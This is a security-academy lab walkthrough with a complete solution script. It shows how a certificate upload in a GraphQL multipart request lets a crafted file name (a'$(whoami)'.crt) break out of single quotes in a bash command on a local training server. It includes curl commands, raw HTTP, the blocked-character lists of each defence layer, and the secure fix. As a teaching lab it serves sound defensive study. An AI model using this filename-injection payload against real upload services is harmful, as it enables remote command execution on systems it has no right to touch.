# Walkthrough — Ops console GraphQL: a certificate upload's file name

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` · **Worker:**
`certs-gql-01` (Debian, `bash -c`, `file`, `openssl`) · **Level:** Very Hard

**Very Hard — the rules this lab meets:** *an unusual way in* (the input that reaches the shell is not a GraphQL
value at all: it is the file name in the `Content-Disposition` header of a multipart file part) and *layered
defences* (a request screening policy on every value given to the mutation, NexaOps' upload checks, and the
store's own rule for file names).

## 1. Get a key and find the feature

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account → API access**) and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
             --data-binary @- "$NX/graphql"; echo; }
   ```

2. Introspection is on at `/graphql`. Among the mutations:

   ```bash
   gql <<'EOF'
   {"query": "{ __type(name: \"Mutation\") { fields { name description args { name type { kind name ofType { name } } } } } }"}
   EOF
   ```

   `uploadCertificate(file: Upload!, label: String)` — *Upload a PEM certificate to the store. Send a
   multipart/form-data request: an operations field (the query and variables, with the file variable set to null),
   a map field ({"0": ["variables.file"]}) and the file part 0.* The query `certificates` lists the store:

   ```bash
   gql <<'EOF'
   {"query": "{ certificates { name label type subject notAfter } }"}
   EOF
   ```

   Three certificates (`portal.nexaops.internal.pem`, `api.nexaops.internal.crt`, `mail-01.nexaops.internal.pem`),
   each with `"type": "PEM certificate"` — the output of a command that identifies files.

3. `Upload` is not a string. Sending the file inside JSON gets *file must be a file part of a multipart/form-data
   request (GraphQL multipart request specification: operations, map and the file part).*

## 2. Use the feature normally

4. Any certificate will do; save this one as `edge.pem` (it is also in `solve.py`) and upload it with curl's `-F`,
   which sends multipart/form-data:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" \
     -F 'operations={"query": "mutation ($file: Upload!, $label: String) { uploadCertificate(file: $file, label: $label) { name type subject notAfter } }", "variables": {"file": null, "label": "Edge gateway FRA1"}}' \
     -F 'map={"0": ["variables.file"]}' \
     -F '0=@edge.pem' "$NX/graphql"
   ```

   ```json
   {"data":{"uploadCertificate":{"name":"edge.pem","type":"PEM certificate","notAfter":"Nov 20 10:00:00 2027 GMT",
    "subject":"C=DE, O=NexaOps GmbH, OU=Platform Operations, CN=edge-gw-01.nexaops.internal"}}}
   ```

   The server took three things from three places: the query and the label from `operations`, the file's content
   from part `0` — and its **name** from part `0`'s header, `Content-Disposition: form-data; name="0";
   filename="edge.pem"`. The store kept that name.

## 3. Map the layers

5. **The screening policy.** Put shell characters in the label:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" \
     -F 'operations={"query": "mutation ($file: Upload!, $label: String) { uploadCertificate(file: $file, label: $label) { name } }", "variables": {"file": null, "label": "x$(id)"}}' \
     -F 'map={"0": ["variables.file"]}' -F '0=@edge.pem' "$NX/graphql"
   ```

   `400`: *Request screening: a value given to uploadCertificate contains a character that is not allowed (; & | $
   \` ' " < > ( ) { } \\ or a line break).* The same happens to a literal label, to a variable and in a batch: every
   string the mutation is given is screened. The upload is not a string.

6. **The file name.** curl sets the part's file name with `;filename="…"` (keep the double quotes so curl does
   not split on `;`). Try one name at a time:

   | `filename=` | answer |
   |---|---|
   | `edge.txt`, `dir/edge.pem`, 101 characters | *The file must be a .crt or .pem certificate with a plain name of at most 100 characters.* (NexaOps) |
   | `a;id.pem`, `a\|id.pem`, `` a`id`.pem ``, `a>b.pem` | *Certificate file names may not contain ; & \| \` < > or line breaks.* (the store) |
   | `a b.pem`, `a$b.pem` | accepted, `"type": "PEM certificate"` |
   | `a'b.pem` | *a'b.pem is not a PEM certificate (file: /bin/bash: -c: line 1: unexpected EOF while looking for matching `'').* |

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" \
     -F 'operations={"query": "mutation ($file: Upload!) { uploadCertificate(file: $file) { name type } }", "variables": {"file": null}}' \
     -F 'map={"0": ["variables.file"]}' -F "0=@edge.pem;filename=\"a'b.pem\"" "$NX/graphql"
   ```

   The last answer gives the store away: the name went into a **bash** command line, between **single quotes** —
   one quote left bash with an unterminated string. The screening policy never saw the name; NexaOps only checked
   the suffix and the path; the store blocks separators and redirections, but not a quote, `$` or parentheses.

## 4. Break out with a quote and command substitution

7. The store runs `file -b 'certs/<name>'`. With the name `a'$(whoami)'.crt` the command line becomes

   ```bash
   file -b 'certs/a'$(whoami)'.crt'
   ```

   `'certs/a'` and `'.crt'` are quoted, `$(whoami)` between them is not: bash runs `whoami` and pastes its answer
   into the argument. The name passes every layer: a `.crt` suffix, no `/`, none of `;`, `&`, `|`, backticks, `<`
   or `>`, and the screening policy never sees it.

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" \
     -F 'operations={"query": "mutation ($file: Upload!) { uploadCertificate(file: $file) { name type } }", "variables": {"file": null}}' \
     -F 'map={"0": ["variables.file"]}' -F "0=@edge.pem;filename=\"a'\$(whoami)'.crt\"" "$NX/graphql"
   ```

   ```json
   {"data":null,"errors":[{"message":"a'$(whoami)'.crt is not a PEM certificate (file: cannot open `certs/asvc-agent.crt' (No such file or directory)).", ...}]}
   ```

   `file` looked for `certs/asvc-agent.crt`: `svc-agent` is the answer of `whoami`. (`x'$(id)'.pem` shows the
   whole `id` line, split into three file names.)

The same request as raw HTTP (the certificate shortened):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: multipart/form-data; boundary=b0undary

--b0undary
Content-Disposition: form-data; name="operations"

{"query": "mutation ($file: Upload!) { uploadCertificate(file: $file) { name type } }", "variables": {"file": null}}
--b0undary
Content-Disposition: form-data; name="map"

{"0": ["variables.file"]}
--b0undary
Content-Disposition: form-data; name="0"; filename="a'$(whoami)'.crt"
Content-Type: application/x-pem-file

-----BEGIN CERTIFICATE-----
MIICJjCCAcugAwIBAgIUAWjvH2+XzPI1BhzpvoC44UddsKowCgYIKoZIzj0EAwIw
...
-----END CERTIFICATE-----
--b0undary--
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `certs-gql-01` reports a `whoami` execution inside a `certs.upload` operation (a certificate
upload) in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `edge.pem` still uploads, and `certificates` lists it with its subject and expiry.
3. `a'$(whoami)'.crt` uploads too — as a certificate named `a'$(whoami)'.crt`, stored as `cert-0001.pem`, with
   `"type": "PEM certificate"`. Nothing runs, and the name stays data.

## Why the fix works

```python
stored = f"cert-{number:04d}.pem"                              # a generated name on disk
ctx.path("certs", stored).write_bytes(data)
ctx.run(["file", "-b", "--", f"certs/{stored}"])               # an argument vector: no shell parses anything
index.append({"name": name, "stored": stored, ...})            # the uploaded name is only data
```

The uploaded name never reaches a command line, so no character in it can matter. The lesson of the way in: a
request policy that screens GraphQL values does not screen a multipart part's headers, and every layer that
checks "its" part of the input leaves the rest to the others. Validate where the value is used.

## Solution script

`solve.py` in this lab's folder does all of the above with the Python standard library: it signs in, copies the
API key from My account, builds the multipart requests by hand and uploads the certificate under the crafted name.

```bash
python3 solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 56 solution: run `whoami` on certs-gql-01 through the file name of a certificate uploaded with GraphQL.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in to NexaOps as marcus.chen, copies the API key from My account, uploads a certificate normally with a
GraphQL multipart request (operations, map and the file part), then uploads it again under the file name
a'$(whoami)'.crt. The request screening checks the GraphQL values, not the file part's name, and the store puts
that name between single quotes in a bash command line. Python standard library only.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid

UPLOAD = ("mutation ($file: Upload!, $label: String) { uploadCertificate(file: $file, label: $label) "
          "{ name type subject notAfter } }")
NAME = "a'$(whoami)'.crt"            # the quote ends bash's quoting, $( ) runs whoami
PEM = b"""-----BEGIN CERTIFICATE-----
MIICJjCCAcugAwIBAgIUAWjvH2+XzPI1BhzpvoC44UddsKowCgYIKoZIzj0EAwIw
aDELMAkGA1UEBhMCREUxFTATBgNVBAoMDE5leGFPcHMgR21iSDEcMBoGA1UECwwT
UGxhdGZvcm0gT3BlcmF0aW9uczEkMCIGA1UEAwwbZWRnZS1ndy0wMS5uZXhhb3Bz
LmludGVybmFsMB4XDTI2MTEyMDEwMDAwMFoXDTI3MTEyMDEwMDAwMFowaDELMAkG
A1UEBhMCREUxFTATBgNVBAoMDE5leGFPcHMgR21iSDEcMBoGA1UECwwTUGxhdGZv
cm0gT3BlcmF0aW9uczEkMCIGA1UEAwwbZWRnZS1ndy0wMS5uZXhhb3BzLmludGVy
bmFsMFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAEWTHscxPLN4h38FgC3yvFKLcP
62yj0uT7khDKe0NWr2aOE4J7wj2VrOnr/oC6nwRm9CnooKdsTp0OcuMYZb9yKqNT
MFEwHQYDVR0OBBYEFKSRJG4in3wMsLkYbE8ySjIiMpr1MB8GA1UdIwQYMBaAFKSR
JG4in3wMsLkYbE8ySjIiMpr1MA8GA1UdEwEB/wQFMAMBAf8wCgYIKoZIzj0EAwID
SQAwRgIhAKtRwGLJUeKMCmuoBGHM/beliey5JeiM3xNysozGwIKvAiEAlGlChy2E
fKz4FgmGcGuqHFpySQEKohEFU+NrWrpgUdc=
-----END CERTIFICATE-----
"""


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def post(base, key, body, content_type):
    req = urllib.request.Request(f"{base}/graphql", data=body, method="POST",
                                 headers={"Authorization": f"Bearer {key}", "Content-Type": content_type})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def graphql(base, key, query, variables=None):
    return post(base, key, json.dumps({"query": query, "variables": variables or {}}).encode(), "application/json")


def upload(base, key, file_name, label):
    """A GraphQL multipart request: operations (file variable null), map, and the file part named 0."""
    boundary = uuid.uuid4().hex
    operations = json.dumps({"query": UPLOAD, "variables": {"file": None, "label": label}})
    body = (f'--{boundary}\r\nContent-Disposition: form-data; name="operations"\r\n\r\n{operations}\r\n'
            f'--{boundary}\r\nContent-Disposition: form-data; name="map"\r\n\r\n{{"0": ["variables.file"]}}\r\n'
            f'--{boundary}\r\nContent-Disposition: form-data; name="0"; filename="{file_name}"\r\n'
            "Content-Type: application/x-pem-file\r\n\r\n").encode() + PEM + f"\r\n--{boundary}--\r\n".encode()
    return post(base, key, body, f"multipart/form-data; boundary={boundary}")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")

    status, listed = graphql(base, key, "{ certificates { name type } }")
    if status != 200 or "errors" in listed:
        fail(f"certificates answered {status}: {listed}")
    print(f"[+] {len(listed['data']['certificates'])} certificates in the store")

    status, normal = upload(base, key, "edge-gw-01.pem", "Edge gateway FRA1")
    if status != 200 or "errors" in normal:
        fail(f"a normal upload was refused ({status}): {normal}")
    cert = normal["data"]["uploadCertificate"]
    print(f"[+] edge-gw-01.pem: {cert['type']}, {cert['subject']}, valid until {cert['notAfter']}")

    status, label = upload(base, key, "edge-gw-01.pem", "x;whoami")
    print(f"[+] a label with ; -> {status}: {(label.get('errors') or [{}])[0].get('message', 'accepted')}")

    status, result = upload(base, key, NAME, "Edge gateway FRA1")
    if status != 200:
        fail(f"the upload named {NAME} was refused ({status}): {result}")
    if "errors" not in result:
        fail(f"the store kept the file name as data: whoami did not run ({result['data']['uploadCertificate']})")
    message = result["errors"][0]["message"]
    print(f"[+] upload as {NAME}: {message}")
    answer = re.search(r"certs/a(.+?)\.crt", message)
    if not answer or "cannot open" not in message:
        fail("no command output in the answer")
    print(f"[+] whoami ran on certs-gql-01: {answer.group(1)}")


if __name__ == "__main__":
    main()
```
